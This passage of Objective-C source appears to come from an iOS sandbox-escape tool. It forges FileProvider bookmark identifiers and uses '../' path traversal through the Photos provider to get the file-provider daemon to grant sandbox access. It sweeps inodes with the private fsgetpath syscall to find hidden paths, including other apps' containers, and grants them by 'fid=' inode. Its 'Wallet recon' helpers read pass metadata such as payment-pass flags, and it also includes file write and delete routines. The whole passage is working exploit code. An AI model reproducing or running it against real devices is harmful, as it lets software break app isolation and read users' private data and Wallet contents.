            v = OSSwapHostToLittleInt32([kv[0] unsignedIntValue]); [body appendBytes:&v length:4];
            v = OSSwapHostToLittleInt32([kv[1] unsignedIntValue]); [body appendBytes:&v length:4];
            v = 0; [body appendBytes:&v length:4];
        }
    }
    for (NSUInteger i = 0; i + 1 < tocOffsets.count; i++) {
        uint32_t nextOff = OSSwapHostToLittleInt32([tocOffsets[i + 1] unsignedIntValue]);
        [body replaceBytesInRange:NSMakeRange([tocOffsets[i] unsignedIntValue] + 12, 4)
                        withBytes:&nextOff length:4];
    }
    uint32_t firstTOC = OSSwapHostToLittleInt32([tocOffsets[0] unsignedIntValue]);
    [body replaceBytesInRange:NSMakeRange(0, 4) withBytes:&firstTOC length:4];

    NSMutableData *outBM = [NSMutableData dataWithBytes:src.bytes length:hdr];
    [outBM appendData:body];
    uint32_t total = OSSwapHostToLittleInt32((uint32_t)outBM.length);
    [outBM replaceBytesInRange:NSMakeRange(4, 4) withBytes:&total length:4];
    return outBM;
}

/// Resolve and report which URL came back - the whole point of the swap tests is WHICH
/// path the daemon hands back, not merely whether it succeeded.


/// Swap one `fp:` identifier's item component, keeping everything else - including the
/// 32-byte base64 prefix - byte for byte.


static NSString *FPIDMake(NSString *blob, NSString *provider, NSString *domain, NSString *item) {
    return [NSString stringWithFormat:@"fp:/%@/%@/%@/%@", blob, provider, domain, item];
}

#pragma mark - fsgetpath

#include <sys/syscall.h>
#include <sys/mount.h>

#ifndef SYS_fsgetpath
#define SYS_fsgetpath 557
#endif

/// fsgetpath(buf, buflen, fsid*, objid) -> length, or -1/errno.
static long FsGetPath(char *buf, size_t len, fsid_t fsid, uint64_t objid) {
    return syscall(SYS_fsgetpath, buf, len, &fsid, objid);
}

#pragma mark - inode sweep as a capability

static NSArray<NSDictionary *> *gSweep = nil;

static NSLock *SweepLock(void) {
    static NSLock *lock;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ lock = [NSLock new]; });
    return lock;
}

static NSArray<NSDictionary *> *SweepSnapshot(void) {
    NSLock *lock = SweepLock();
    [lock lock];
    NSArray<NSDictionary *> *snapshot = gSweep;
    [lock unlock];
    return snapshot;
}

NSDictionary *hd_inode_sweep(unsigned long long maxInodes, double seconds) {
    struct statfs sfs;
    if (statfs("/private/var/mobile", &sfs) != 0)
        return @{ @"tried": @0, @"resolved": @0, @"hidden": @0, @"elapsed": @0,
                  @"categories": @[], @"paths": @[] };
    fsid_t fsid = sfs.f_fsid;
    NSString *ourContainer = [[[NSSearchPathForDirectoriesInDomains(
        NSDocumentDirectory, NSUserDomainMask, YES) firstObject]
        stringByDeletingLastPathComponent] copy];

    NSMutableArray<NSDictionary *> *paths = [NSMutableArray array];
    NSDate *t0 = [NSDate date];
    unsigned long long tried = 0, resolved = 0, hidden = 0;
    char buf[PATH_MAX];

    // name -> @[total, hidden, NSMutableArray samples]
    NSMutableDictionary *cats = [NSMutableDictionary dictionary];
    void (^bump)(NSString *, BOOL, NSString *) = ^(NSString *cat, BOOL isHidden, NSString *p) {
        NSMutableArray *c = cats[cat];
        if (!c) { c = [NSMutableArray arrayWithObjects:@0, @0, [NSMutableArray array], nil]; cats[cat] = c; }
        c[0] = @([c[0] unsignedLongLongValue] + 1);
        if (isHidden) {
            c[1] = @([c[1] unsignedLongLongValue] + 1);
            NSMutableArray *samples = c[2];
            if (samples.count < 8) [samples addObject:p];
        }
    };

    for (unsigned long long ino = 1; ino <= maxInodes; ino++) {
        if (-[t0 timeIntervalSinceNow] > seconds) break;
        tried++;
        if (FsGetPath(buf, sizeof(buf), fsid, ino) < 0) continue;
        resolved++;
        NSString *p = @(buf);
        if (!p) continue;
        struct stat st;
        BOOL accessible = (lstat(p.fileSystemRepresentation, &st) == 0);
        if (!accessible) hidden++;

        NSString *cat;
        if (ourContainer.length && [p hasPrefix:ourContainer]) {
            cat = @"our own container";
        } else if ([p hasPrefix:@"/private/var/mobile/Containers/Data/Application/"]) {
            cat = @"other apps' data containers";
        } else if ([p hasPrefix:@"/private/var/mobile/Containers/Shared/AppGroup/"]) {
            cat = @"app groups";
        } else if ([p hasPrefix:@"/private/var/mobile/Containers/Data/PluginKitPlugin/"]) {
            cat = @"app extensions";
        } else if ([p hasPrefix:@"/private/var/mobile/Library/"]) {
            cat = @"user Library";
        } else if ([p hasPrefix:@"/private/var/mobile/Media/"]) {
            cat = @"user Media";
        } else {
            cat = @"other";
        }
        bump(cat, !accessible, p);

        [paths addObject:@{ @"ino": @(ino), @"path": p, @"accessible": @(accessible) }];
    }

    NSMutableArray *catsOut = [NSMutableArray array];
    for (NSString *k in [cats.allKeys sortedArrayUsingComparator:^NSComparisonResult(NSString *a, NSString *b) {
        return [cats[b][0] compare:cats[a][0]];
    }]) {
        NSArray *c = cats[k];
        [catsOut addObject:@{ @"name": k, @"total": c[0], @"hidden": c[1], @"samples": c[2] }];
    }

    double el = -[t0 timeIntervalSinceNow];
    L(@"inode sweep: %llu tried, %llu resolved, %llu hidden, %.2fs", tried, resolved, hidden, el);
    for (NSDictionary *c in catsOut)
        L(@"   %-32s total %@  hidden %@", [c[@"name"] UTF8String], c[@"total"], c[@"hidden"]);

    NSArray<NSDictionary *> *completed = [paths copy];
    NSLock *lock = SweepLock();
    [lock lock];
    gSweep = completed;
    [lock unlock];

    return @{ @"tried": @(tried), @"resolved": @(resolved), @"hidden": @(hidden),
              @"elapsed": @(el), @"categories": catsOut, @"paths": completed };
}

/// A carrier bookmark plus the two identifier components we must reuse verbatim: the
/// prefix (ignored by the daemon but structurally required) and a REAL domain UUID.
static BOOL FPCarrier(NSData **outBM, NSString **outBlob, NSString **outDomain) {
    static NSData *bm; static NSString *blob, *dom;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        hd_grant(@"/private/var/mobile/Library/Mobile Documents");
        NSString *e = nil;
        NSData *b = BookmarkFor(@"/private/var/mobile/Library/Mobile Documents/com~apple~CloudDocs", &e);
        NSData *rec = BMRecordFor(b, 0x2070, NULL);
        NSString *fpid = rec ? [[NSString alloc] initWithData:rec encoding:NSUTF8StringEncoding] : nil;
        NSArray *p = [fpid componentsSeparatedByString:@"/"];
        if (p.count >= 4) { bm = b; blob = p[1]; dom = p[3]; }
    });
    if (!bm) return NO;
    if (outBM) *outBM = bm;
    if (outBlob) *outBlob = blob;
    if (outDomain) *outDomain = dom;
    return YES;
}


static NSDictionary *ProbeProviderDomainTimeout(NSString *prov, NSString *domOverride,
                                                NSString *item, NSTimeInterval timeout) {
    NSData *bm; NSString *blob, *dom;
    if (!FPCarrier(&bm, &blob, &dom))
        return @{ @"provider": prov, @"state": @"error", @"error": @"no carrier bookmark" };
    // nil means "reuse the carrier domain"; an empty string is a real empty
    // domain and must serialize as `provider//item`. The old length check made
    // every intended empty-domain probe silently reuse CloudDocs' UUID.
    if (domOverride != nil) dom = domOverride;
    NSString *fpid = [NSString stringWithFormat:@"fp:/%@/%@/%@/%@", blob, prov, dom, item];
    NSString *er = nil;
    NSData *forged = RebuildWithKey(bm, 0x2070, [fpid dataUsingEncoding:NSUTF8StringEncoding],
                                    0x0101, NO, &er);
    if (!forged)
        return @{ @"provider": prov, @"state": @"error", @"error": er ?: @"rebuild failed" };
    NSString *u = nil, *err = nil; NSData *sc = nil;
    if (!ResolveOnceTimeout(forged, &u, &sc, &err, timeout)) {
        // -2001 no such provider; -2014 invalid provider; -1005 answered without item.
        // Timeouts and unrelated errors are not evidence that a provider is absent.
        BOOL registered = [err containsString:@"-1005"];
        BOOL absent = [err containsString:@"-2001"] || [err containsString:@"-2014"];
        NSString *state = registered ? @"registered" : absent ? @"absent" : @"error";
        return @{ @"provider": prov, @"state": state, @"error": err ?: @"?" };
    }
    ConsumeScope(sc);
    NSString *real = NormalizedPrivatePath(u);
    long entries = -1;
    DIR *d = opendir(real.fileSystemRepresentation);
    if (d) {
        entries = 0;
        struct dirent *e;
        while ((e = readdir(d))) {
            if (!strcmp(e->d_name, ".") || !strcmp(e->d_name, "..")) continue;
            entries++;
        }
        closedir(d);
    }
    return @{ @"provider": prov, @"state": @"granted", @"path": real, @"url": u ?: @"",
              @"tokenClass": TokenClass(sc), @"tokenBytes": @(sc.length),
              @"writable": @(access(real.fileSystemRepresentation, W_OK) == 0),
              @"entries": @(entries), @"item": item };
}

static NSDictionary *ProbeProviderDomain(NSString *prov, NSString *domOverride, NSString *item) {
    return ProbeProviderDomainTimeout(prov, domOverride, item, 8);
}

#pragma mark - granting by inode, and the whole-volume browser

/// path -> inode, built from the sweep. fsgetpath names paths the sandbox hides, so this
/// map covers targets we cannot `stat` and therefore cannot bookmark by path at all.
static NSDictionary<NSString *, NSNumber *> *gInoOf = nil;

static NSDictionary<NSString *, NSNumber *> *BuildInoMap(void) {
    // Built exactly once from one completed sweep snapshot. dispatch_once blocks the
    // second caller until the immutable map is fully published.
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        NSArray<NSDictionary *> *paths = SweepSnapshot();
        if (!paths.count) paths = hd_inode_sweep(1200000, 10)[@"paths"];
        NSMutableDictionary *m = [NSMutableDictionary dictionary];
        for (NSDictionary *en in paths) {
            NSString *p = en[@"path"];
            if (!p) continue;
            m[p] = en[@"ino"];
            // fsgetpath reports /private/var/...; callers often hold the /var/... spelling.
            if ([p hasPrefix:@"/private"]) m[[p substringFromIndex:8]] = en[@"ino"];
            else m[[@"/private" stringByAppendingString:p]] = en[@"ino"];
        }
        gInoOf = [m copy];
        L(@"inode map: %lu paths", (unsigned long)gInoOf.count);
    });
    return gInoOf;
}

/// Grant a path through the LocalStorage provider's `fid=<inode>` item namespace rather
/// than through a path bookmark. Works on paths that cannot be stat'd, which is the whole
/// point: those cannot be bookmarked by path at all.
static unsigned long long ResolveInodeByWalk(NSString *path);

NSDictionary *hd_fid_grant(NSString *path) {
    if (!gProxy) hd_connect();
    NSDictionary<NSString *, NSNumber *> *map = BuildInoMap();
    NSNumber *ino = map[path];
    if (!ino) {
        struct stat st;
        if (lstat(path.fileSystemRepresentation, &st) == 0) ino = @(st.st_ino);
    }
    if (!ino) {
        unsigned long long walked = ResolveInodeByWalk(path);
        if (walked) ino = @(walked);
    }
    if (!ino)
        return @{ @"ok": @NO, @"path": path, @"stage": @"no-inode",
                  @"detail": @"the sweep never named this path, so its inode is unknown" };
    NSDictionary *r = ProbeProviderDomain(@"com.apple.FileProvider.LocalStorage", @"",
                                          [NSString stringWithFormat:@"fid=%@", ino]);
    BOOL ok = [r[@"state"] isEqualToString:@"granted"];
    return @{ @"ok": @(ok), @"path": path, @"ino": ino,
              @"resolved": r[@"path"] ?: @"", @"tokenClass": r[@"tokenClass"] ?: @"none",
              @"tokenBytes": r[@"tokenBytes"] ?: @0, @"writable": r[@"writable"] ?: @NO,
              @"entries": r[@"entries"] ?: @(-1),
              @"stage": ok ? @"done" : @"refused", @"detail": r[@"error"] ?: @"" };
}

/// Grant one inode through the LocalStorage fid= namespace. On success the scope is
/// consumed inside ProbeProviderDomain, so the path is openable process-wide afterwards.
static NSDictionary *GrantFid(unsigned long long ino) {
    return ProbeProviderDomain(@"com.apple.FileProvider.LocalStorage", @"",
                               [NSString stringWithFormat:@"fid=%llu", ino]);
}

/// Fast path: walk from /private/var/mobile to the target using fid=<inode> grants.
/// Avoids the full 1.2M-inode sweep; returns nil so callers can fall back.
static NSDictionary *FastFidGrant(NSString *path, NSMutableArray *log) {
    NSString *canonical = NormalizedPrivatePath([path stringByStandardizingPath]);
    if (![canonical isEqualToString:@"/private/var/mobile"] &&
        ![canonical hasPrefix:@"/private/var/mobile/"]) {
        return nil;
    }

    unsigned long long anchorIno = 0;
    for (unsigned long long i = 1; i <= 512; i++) {
        NSDictionary *r = GrantFid(i);
        if ([r[@"state"] isEqualToString:@"granted"] &&
            [NormalizedPrivatePath(r[@"path"]) isEqualToString:@"/private/var/mobile"]) {
            anchorIno = i;
            break;
        }
    }
    if (!anchorIno) {
        [log addObject:@"fast fid: /private/var/mobile not found"];
        return nil;
    }

    NSArray<NSString *> *comps = canonical.pathComponents;
    if (comps.count < 4) return nil;
    unsigned long long curIno = anchorIno;
    NSString *curPath = @"/private/var/mobile";

    for (NSUInteger i = 4; i < comps.count; i++) {
        NSString *want = comps[i];
        if (![GrantFid(curIno)[@"state"] isEqualToString:@"granted"]) {
            [log addObject:[NSString stringWithFormat:@"fast fid: grant %@ failed", curPath]];
            return nil;
        }
        DIR *d = opendir(curPath.fileSystemRepresentation);
        if (!d) {
            [log addObject:[NSString stringWithFormat:@"fast fid: opendir %@ errno=%d", curPath, errno]];
            return nil;
        }
        unsigned long long next = 0;
        struct dirent *e;
        while ((e = readdir(d))) {
            if (!strcmp(e->d_name, want.fileSystemRepresentation)) { next = e->d_ino; break; }
        }
        closedir(d);
        if (!next) {
            [log addObject:[NSString stringWithFormat:@"fast fid: %@ missing in %@", want, curPath]];
            return nil;
        }
        curIno = next;
        curPath = [curPath stringByAppendingPathComponent:want];
    }

    NSDictionary *r = GrantFid(curIno);
    if (![r[@"state"] isEqualToString:@"granted"]) {
        [log addObject:[NSString stringWithFormat:@"fast fid: final grant %@ failed", canonical]];
        return nil;
    }
    return @{
        @"ok": @YES,
        @"stage": @"done",
        @"resolvedPath": NormalizedPrivatePath(r[@"path"] ?: canonical),
        @"tokenClass": r[@"tokenClass"] ?: @"none",
        @"tokenBytes": @0,
        @"handle": @1,
        @"gainedAccess": @YES,
        @"writable": r[@"writable"] ?: @NO,
        @"entries": r[@"entries"] ?: @(-1),
        @"detail": @"fast fid walk",
    };
}

static unsigned long long ResolveInodeByWalk(NSString *path) {
    NSDictionary<NSString *, NSNumber *> *map = BuildInoMap();
    NSNumber *known = map[path];
    if (known) return known.unsignedLongLongValue;

    NSArray<NSString *> *comps = path.pathComponents;   // "/","private","var","mobile",...
    NSString *anchor = nil; unsigned long long anchorIno = 0; NSUInteger anchorIdx = 0;

    // Deepest ancestor already in the sweep map.
    for (NSInteger i = (NSInteger)comps.count - 1; i >= 1; i--) {
        NSString *a = [NSString pathWithComponents:
                       [comps subarrayWithRange:NSMakeRange(0, (NSUInteger)i)]];
        NSNumber *n = map[a];
        if (n) { anchor = a; anchorIno = n.unsignedLongLongValue; anchorIdx = (NSUInteger)i; break; }
    }
    // Bootstrap from the Data-volume home if nothing above the leaf was swept.
    if (!anchor) {
        for (NSString *boot in @[@"/private/var/mobile", @"/private/var"]) {
            if (![path hasPrefix:boot]) continue;
            for (unsigned long long i = 1; i <= 512; i++) {
                NSDictionary *r = GrantFid(i);
                if ([r[@"state"] isEqualToString:@"granted"] && [r[@"path"] isEqualToString:boot]) {
                    anchor = boot; anchorIno = i; anchorIdx = boot.pathComponents.count; break;
                }
            }
            if (anchor) break;
        }
    }
    if (!anchor) return 0;

    unsigned long long curIno = anchorIno;
    NSString *curPath = anchor;
    for (NSUInteger i = anchorIdx; i < comps.count; i++) {
        NSString *want = comps[i];
        if (![GrantFid(curIno)[@"state"] isEqualToString:@"granted"]) return 0;
        DIR *d = opendir(curPath.fileSystemRepresentation);
        if (!d) return 0;
        unsigned long long next = 0;
        struct dirent *e;
        while ((e = readdir(d))) {
            if (!strcmp(e->d_name, want.fileSystemRepresentation)) { next = e->d_ino; break; }
        }
        closedir(d);
        if (!next) return 0;
        curIno = next;
        curPath = [curPath stringByAppendingPathComponent:want];
        // Deliberately not caching into gInoOf: after BuildInoMap publishes it, the map is
        // read concurrently by hd_fid_grant on other tasks, and writing it
        // here would be a mutation-during-read abort. Re-walking a shared parent is cheap.
    }
    return curIno;
}


#pragma mark - bookmark diagnostics

/// Helper: collect every TOC key and its record bytes from a bookmark.
static NSDictionary<NSNumber *, NSArray *> *BMAllKeys(NSData *bm) {
    NSMutableDictionary *out = [NSMutableDictionary dictionary];
    BOOL ok = YES;
    uint32_t hdr = BMRead32(bm, 12, &ok);
    if (!ok || hdr < 16 || hdr > bm.length) return out;
    uint32_t tocOff = BMRead32(bm, hdr, &ok);
    int guard = 0;
    while (tocOff && ok && guard++ < 8) {
        NSUInteger t = hdr + tocOff;
        uint32_t next = BMRead32(bm, t + 12, &ok);
        uint32_t count = BMRead32(bm, t + 16, &ok);
        if (!ok || count > 256) break;
        for (uint32_t i = 0; i < count; i++) {
            NSUInteger e = t + 20 + i * 12;
            uint32_t key = BMRead32(bm, e, &ok);
            (void)BMRead32(bm, e + 4, &ok);
            if (!ok) break;
            uint32_t type = 0;
            NSData *rec = BMRecordFor(bm, key, &type);
            if (rec) out[@(key)] = @[@(type), rec];
        }
        tocOff = next;
    }
    return out;
}

#pragma mark - reply bookmark, wrapper, and error shape

static id ErrorValueDescription(id value) {
    if (!value) return [NSNull null];
    if ([value isKindOfClass:NSURL.class]) return [value path] ?: [value absoluteString];
    if ([value isKindOfClass:NSData.class])
        return [NSString stringWithFormat:@"<NSData %lu bytes>", (unsigned long)[value length]];
    if ([value isKindOfClass:NSString.class] || [value isKindOfClass:NSNumber.class]) return value;
    if ([value isKindOfClass:NSError.class])
        return [NSString stringWithFormat:@"NSError %@ %ld", [value domain], (long)[value code]];
    NSString *description = [[value description] ?: @"<nil>" copy];
    return description.length <= 1000 ? description : [description substringToIndex:1000];
}

static NSArray<NSDictionary *> *ErrorChain(NSError *error) {
    NSMutableArray<NSDictionary *> *chain = [NSMutableArray array];
    NSError *current = error;
    for (NSUInteger depth = 0; current && depth < 8; depth++) {
        NSMutableDictionary *info = [NSMutableDictionary dictionary];
        for (id key in current.userInfo) {
            id value = current.userInfo[key];
            info[[key description]] = [key isEqual:NSUnderlyingErrorKey]
                ? ErrorValueDescription(value) : ErrorValueDescription(value);
        }
        [chain addObject:@{
            @"domain": current.domain,
            @"code": @(current.code),
            @"userInfo": info,
        }];
        current = current.userInfo[NSUnderlyingErrorKey];
        if (![current isKindOfClass:NSError.class]) break;
    }
    return chain;
}

static NSArray<NSString *> *BookmarkKeySummary(NSData *bm) {
    NSDictionary<NSNumber *, NSArray *> *keys = BMAllKeys(bm);
    NSMutableArray<NSString *> *out = [NSMutableArray array];
    for (NSNumber *key in [keys.allKeys sortedArrayUsingSelector:@selector(compare:)]) {
        NSArray *record = keys[key];
        [out addObject:[NSString stringWithFormat:@"0x%04x/0x%04x/%lu",
            key.unsignedIntValue, [record[0] unsignedIntValue],
            (unsigned long)[record[1] length]]];
    }
    return out;
}

static NSDictionary *ReplyShapeResolveWithReplyTimeout(NSData *bm, NSString *label, NSData **outReply,
                                                        NSTimeInterval timeout, BOOL releaseScopes) {
    if (!bm.length) return @{ @"label": label, @"state": @"no-bookmark" };
    __block id wrapper = nil;
    __block NSData *reply = nil;
    __block NSError *replyError = nil;
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    [gProxy resolveBookmarkData:bm completion:^(FPSandboxingURLWrapper *w, NSData *b, NSError *e) {
        wrapper = w;
        reply = b;
        replyError = e;
        dispatch_semaphore_signal(sem);
    }];
    if (dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW,
            (int64_t)(timeout * NSEC_PER_SEC))) != 0)
        return @{ @"label": label, @"state": @"timeout" };

    NSData *scope = nil, *promiseScope = nil, *originalScope = nil;
    NSString *url = nil, *promiseURL = nil, *originalURL = nil;
    id originalWrapper = nil;
    @try {
        scope = [wrapper valueForKey:@"scope"];
        url = [[wrapper valueForKey:@"url"] path];
        promiseScope = [wrapper valueForKey:@"promiseScope"];
        promiseURL = [[wrapper valueForKey:@"promiseURL"] path];
        originalWrapper = [wrapper valueForKey:@"originalDocumentURLWrapper"];
        originalScope = [originalWrapper valueForKey:@"scope"];
        originalURL = [[originalWrapper valueForKey:@"url"] path];
    } @catch (NSException *ex) {
        return @{ @"label": label, @"state": @"kvc-error", @"error": ex.reason };
    }

    NSData *replyFPIDData = BMRecordFor(reply, 0x2070, NULL);
    NSString *replyFPID = replyFPIDData.length
        ? [[NSString alloc] initWithData:replyFPIDData encoding:NSUTF8StringEncoding] : nil;
    NSData *inputFPIDData = BMRecordFor(bm, 0x2070, NULL);
    NSString *inputFPID = inputFPIDData.length
        ? [[NSString alloc] initWithData:inputFPIDData encoding:NSUTF8StringEncoding] : nil;
    char magic[5] = {0};
    if (reply.length >= 4) [reply getBytes:magic range:NSMakeRange(0, 4)];

    NSMutableDictionary *row = [NSMutableDictionary dictionaryWithDictionary:@{
        @"label": label,
        @"state": wrapper ? @"wrapper" : @"refused",
        @"error": replyError.localizedDescription ?: @"",
        @"errorChain": ErrorChain(replyError),
        @"wrapperClass": wrapper ? NSStringFromClass([wrapper class]) : @"",
        @"url": NormalizedPrivatePath(url),
        @"tokenClass": TokenClass(scope),
        @"tokenBytes": @(scope.length),
        @"tokenPreview": TokenPreview(scope),
        @"promiseURL": NormalizedPrivatePath(promiseURL),
        @"promiseBytes": @(promiseScope.length),
        @"originalURL": NormalizedPrivatePath(originalURL),
        @"originalBytes": @(originalScope.length),
        @"inputBytes": @(bm.length),
        @"inputFPID": inputFPID ?: @"",
        @"inputKeys": BookmarkKeySummary(bm),
        @"replyBytes": @(reply.length),
        @"replyPresent": @(reply != nil),
        @"replyEqualsInput": @([reply isEqualToData:bm]),
        @"replyMagic": reply.length >= 4 ? @(magic) : @"",
        @"replyFPID": replyFPID ?: @"",
        @"replyRootFlagBytes": @(BMRecordFor(reply, 0x2030, NULL).length),
        @"replyNestedVolumeBytes": @(BMRecordFor(reply, 0x2040, NULL).length),
        @"replyKeys": BookmarkKeySummary(reply),
    }];
    if (outReply) *outReply = reply;
    int releaseErrors = 0;
    if (scope.length) {
        int64_t handle = ConsumeScope(scope);
        if (releaseScopes && handle >= 0) releaseErrors += sandbox_extension_release(handle) != 0;
    }
    if (promiseScope.length) {
        int64_t handle = ConsumeScope(promiseScope);
        if (releaseScopes && handle >= 0) releaseErrors += sandbox_extension_release(handle) != 0;
    }
    if (originalScope.length) {
        int64_t handle = ConsumeScope(originalScope);
        if (releaseScopes && handle >= 0) releaseErrors += sandbox_extension_release(handle) != 0;
    }
    if (releaseScopes) row[@"releaseErrorCount"] = @(releaseErrors);
    return row;
}

static NSDictionary *ReplyShapeResolveWithReply(NSData *bm, NSString *label, NSData **outReply) {
    return ReplyShapeResolveWithReplyTimeout(bm, label, outReply, 5, NO);
}

static NSDictionary *ReplyShapeResolve(NSData *bm, NSString *label) {
    return ReplyShapeResolveWithReply(bm, label, NULL);
}

#pragma mark - relative path traversal probes

static NSDictionary *TraversalResolve(NSData *carrier, NSString *blob, NSString *item, NSString *expectedPath) {
    NSString *fpid = FPIDMake(blob, @"com.apple.mobileslideshow.PhotosFileProvider", @"", item);
    NSString *err = nil;
    NSData *forged = RebuildWithKey(carrier, 0x2070,
        [fpid dataUsingEncoding:NSUTF8StringEncoding], 0x0101, NO, &err);
    int beforeFD = expectedPath.length ? open(expectedPath.fileSystemRepresentation, O_RDONLY) : -1;
    int beforeError = beforeFD < 0 ? errno : 0;
    if (beforeFD >= 0) close(beforeFD);
    NSMutableDictionary *row = [ReplyShapeResolve(forged, item) mutableCopy];
    NSString *standardized = NormalizedPrivatePath([row[@"url"] stringByStandardizingPath]);
    BOOL urlMatches = expectedPath.length && [standardized isEqualToString:expectedPath];
    NSString *target = expectedPath.length ? expectedPath : row[@"url"];
    int afterFD = target.length ? open(target.fileSystemRepresentation, O_RDONLY) : -1;
    int afterError = afterFD < 0 ? errno : 0;
    unsigned long long afterIno = 0;
    if (afterFD >= 0) {
        struct stat st;
        if (fstat(afterFD, &st) == 0) afterIno = st.st_ino;
        close(afterFD);
    }
    row[@"expectedPath"] = expectedPath ?: @"";
    row[@"standardizedResolvedPath"] = standardized ?: @"";
    row[@"urlMatches"] = @(urlMatches);
    row[@"beforeOpenError"] = @(beforeError);
    row[@"afterOpenError"] = @(afterError);
    row[@"afterInode"] = @(afterIno);
    row[@"newOpenAccess"] = @(expectedPath.length && urlMatches && beforeFD < 0 && afterFD >= 0);
    row[@"bytesRead"] = @0;
    return row;
}

NSDictionary *hd_photos_grant(NSString *path) {
    NSString *mediaRoot = @"/private/var/mobile/Media";
    NSString *containersRoot = @"/private/var/mobile/Containers";
    NSString *canonical = NormalizedPrivatePath([path stringByStandardizingPath]);
    if (!gProxy) hd_connect();
    NSData *carrier = nil;
    NSString *blob = nil, *domain = nil;
    if (!FPCarrier(&carrier, &blob, &domain)) return @{ @"ok": @NO, @"error": @"no carrier" };

    // Containers is reached by climbing one level less than Media.
    NSString *item = nil;
    if ([canonical isEqualToString:mediaRoot] || [canonical hasPrefix:[mediaRoot stringByAppendingString:@"/"]]) {
        item = @"../../../../../Media";
        if (canonical.length > mediaRoot.length)
            item = [item stringByAppendingString:[canonical substringFromIndex:mediaRoot.length]];
    } else if ([canonical hasPrefix:[containersRoot stringByAppendingString:@"/"]]) {
        item = [@"../../../../" stringByAppendingString:[canonical substringFromIndex:containersRoot.length + 1]];
    } else {
        return @{ @"ok": @NO, @"error": @"path must be under /private/var/mobile/Media or /private/var/mobile/Containers" };
    }

    NSMutableDictionary *result = [TraversalResolve(carrier, blob, item, canonical) mutableCopy];
    result[@"ok"] = @([result[@"state"] isEqualToString:@"wrapper"] &&
                      [result[@"urlMatches"] boolValue] && [result[@"afterOpenError"] intValue] == 0);
    return result;
}

#pragma mark - local test helpers (Wallet recon only)

NSDictionary *hd_write_file(NSString *path, NSData *data) {
    const char *p = path.fileSystemRepresentation;
    if (!p) return @{ @"ok": @NO, @"errnoValue": @(EINVAL), @"bytes": @0 };
    int fd = open(p, O_WRONLY | O_CREAT | O_TRUNC, 0644);
    if (fd < 0) return @{ @"ok": @NO, @"errnoValue": @(errno), @"bytes": @0 };
    const uint8_t *bytes = data.bytes;
    NSUInteger total = data.length, written = 0;
    while (written < total) {
        ssize_t n = write(fd, bytes + written, total - written);
        if (n <= 0) {
            int e = errno;
            close(fd);
            return @{ @"ok": @NO, @"errnoValue": @(e), @"bytes": @(written) };
        }
        written += (NSUInteger)n;
    }
    int closeErr = (close(fd) == 0) ? 0 : errno;
    return @{ @"ok": @(closeErr == 0), @"errnoValue": @(closeErr), @"bytes": @(written) };
}

NSDictionary *hd_remove(NSString *path) {
    const char *p = path.fileSystemRepresentation;
    if (!p) return @{ @"ok": @NO, @"errnoValue": @(EINVAL) };
    if (unlink(p) == 0) return @{ @"ok": @YES, @"errnoValue": @0 };
    int saved = errno;
    if (rmdir(p) == 0) return @{ @"ok": @YES, @"errnoValue": @0 };
    return @{ @"ok": @NO, @"errnoValue": @(saved) };
}

/// Try the direct bookmark route first; fall back to the LocalStorage fid=<inode> route.
static NSDictionary *ReconGrant(NSString *path, NSMutableArray *log) {
    NSDictionary *direct = hd_grant(path);
    [log addObject:[NSString stringWithFormat:@"grant %@ -> ok=%@ stage=%@ err=%@",
                    path, direct[@"ok"], direct[@"stage"] ?: @"?", direct[@"error"] ?: @""]];
    if ([direct[@"ok"] boolValue]) return direct;
    NSDictionary *fid = hd_fid_grant(path);
    [log addObject:[NSString stringWithFormat:@"fid %@ -> ok=%@ stage=%@ detail=%@",
                    path, fid[@"ok"], fid[@"stage"] ?: @"?",
                    fid[@"detail"] ?: fid[@"error"] ?: @""]];
    return fid;
}

/// Direct bookmark first, then a targeted fid walk, then the legacy full sweep.
/// The fast path avoids the 10–20s inode scan on every launch.
static NSDictionary *WalletGrant(NSString *path, NSMutableArray *log) {
    NSDictionary *direct = hd_grant(path);
    [log addObject:[NSString stringWithFormat:@"wallet grant %@ -> ok=%@ stage=%@ err=%@",
                    path, direct[@"ok"], direct[@"stage"] ?: @"?", direct[@"error"] ?: @""]];
    if ([direct[@"ok"] boolValue]) return direct;

    NSDictionary *fast = FastFidGrant(path, log);
    if (fast) {
        [log addObject:[NSString stringWithFormat:@"wallet fid %@ -> ok=%@ path=%@",
                        path, fast[@"ok"], fast[@"resolvedPath"] ?: @"?"]];
        return fast;
    }
    return ReconGrant(path, log);
}

static NSArray<NSString *> *ReconChildNames(NSString *dir, NSUInteger limit) {
    NSDictionary *listing = hd_list(dir);
    NSArray *entries = listing[@"entries"] ?: @[];
    NSMutableArray<NSString *> *names = [NSMutableArray array];
    for (NSDictionary *e in entries) {
        if (names.count >= limit) break;
        NSString *name = e[@"name"] ?: @"?";
        [names addObject:[NSString stringWithFormat:@"%@%@ (%@ B)",
                          [e[@"isDir"] boolValue] ? @"d " : @"- ",
                          name, e[@"size"] ?: @0]];
    }
    return names;
}

static NSDictionary *ReconPassMetadata(NSString *pkpassDir) {
    NSString *passJSON = [pkpassDir stringByAppendingPathComponent:@"pass.json"];
    NSDictionary *rd = hd_read(passJSON, 0, 262144);
    if (![rd[@"ok"] boolValue])
        return @{ @"error": [NSString stringWithFormat:@"read errno=%@", rd[@"errnoValue"] ?: @"?"] };
    NSData *data = rd[@"data"];
    if (!data.length) return @{ @"error": @"empty" };
    id obj = [NSJSONSerialization JSONObjectWithData:data options:0 error:NULL];
    if (![obj isKindOfClass:NSDictionary.class]) return @{ @"error": @"not a JSON object" };
    NSDictionary *d = (NSDictionary *)obj;
    NSMutableDictionary *out = [NSMutableDictionary dictionary];
    for (NSString *k in @[@"passTypeIdentifier", @"organizationName", @"description",
                           @"formatVersion", @"transitType", @"logoText"]) {
        if (d[k]) out[k] = d[k];
    }
    out[@"hasPaymentPass"] = @(d[@"paymentPass"] != nil);
    out[@"hasNFC"] = @(d[@"nfc"] != nil);
    return out;
}

static NSDictionary *ReconManifestSummary(NSString *pkpassDir) {
    NSString *manifest = [pkpassDir stringByAppendingPathComponent:@"manifest.json"];
    NSDictionary *rd = hd_read(manifest, 0, 131072);
    if (![rd[@"ok"] boolValue])
        return @{ @"error": [NSString stringWithFormat:@"read errno=%@", rd[@"errnoValue"] ?: @"?"] };
    NSData *data = rd[@"data"];
    id obj = [NSJSONSerialization JSONObjectWithData:data options:0 error:NULL];
